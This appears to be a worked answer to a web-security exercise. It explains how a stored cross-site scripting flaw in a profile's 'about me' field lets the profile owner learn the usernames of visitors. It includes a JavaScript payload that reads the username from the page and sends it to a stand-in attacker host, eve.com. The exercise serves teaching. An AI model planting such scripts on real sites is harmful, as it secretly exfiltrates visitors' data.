# Answer to Question A: Privacy Violation

Eve can exploit the Cross-Site Scripting (XSS) vulnerability in the *about me* section of her profile to discover the usernames of users visiting her profile. Here's how she can do it:

1. **Inject Malicious Script**: Eve can include a malicious script in her *about me* section that sends a request to a server she controls whenever her profile is viewed. This script can extract the username displayed in the corner of the page.

2. **Extract Username**: The script can use JavaScript to access the DOM (Document Object Model) and extract the username from the HTML element where it is displayed.

3. **Send Data to Eve's Server**: The script can send the extracted username to a server controlled by Eve. This can be done using an AJAX request or by loading an image from Eve's server with the username as a query parameter.

Here is an example of what the malicious script might look like:

```html
<script>
  // Extract the username from the DOM
  const username = document.querySelector('.username').textContent;
  
  // Send the username to Eve's server
  fetch('http://eve.com/steal?username=' + encodeURIComponent(username))
    .then(response => response.text())
    .then(data => console.log(data))
    .catch(error => console.error('Error:', error));
</script>
```

When a user visits Eve's profile, this script will execute, sending the user's username to Eve's server. Eve can then collect and analyze this data to discover the usernames of users visiting her profile.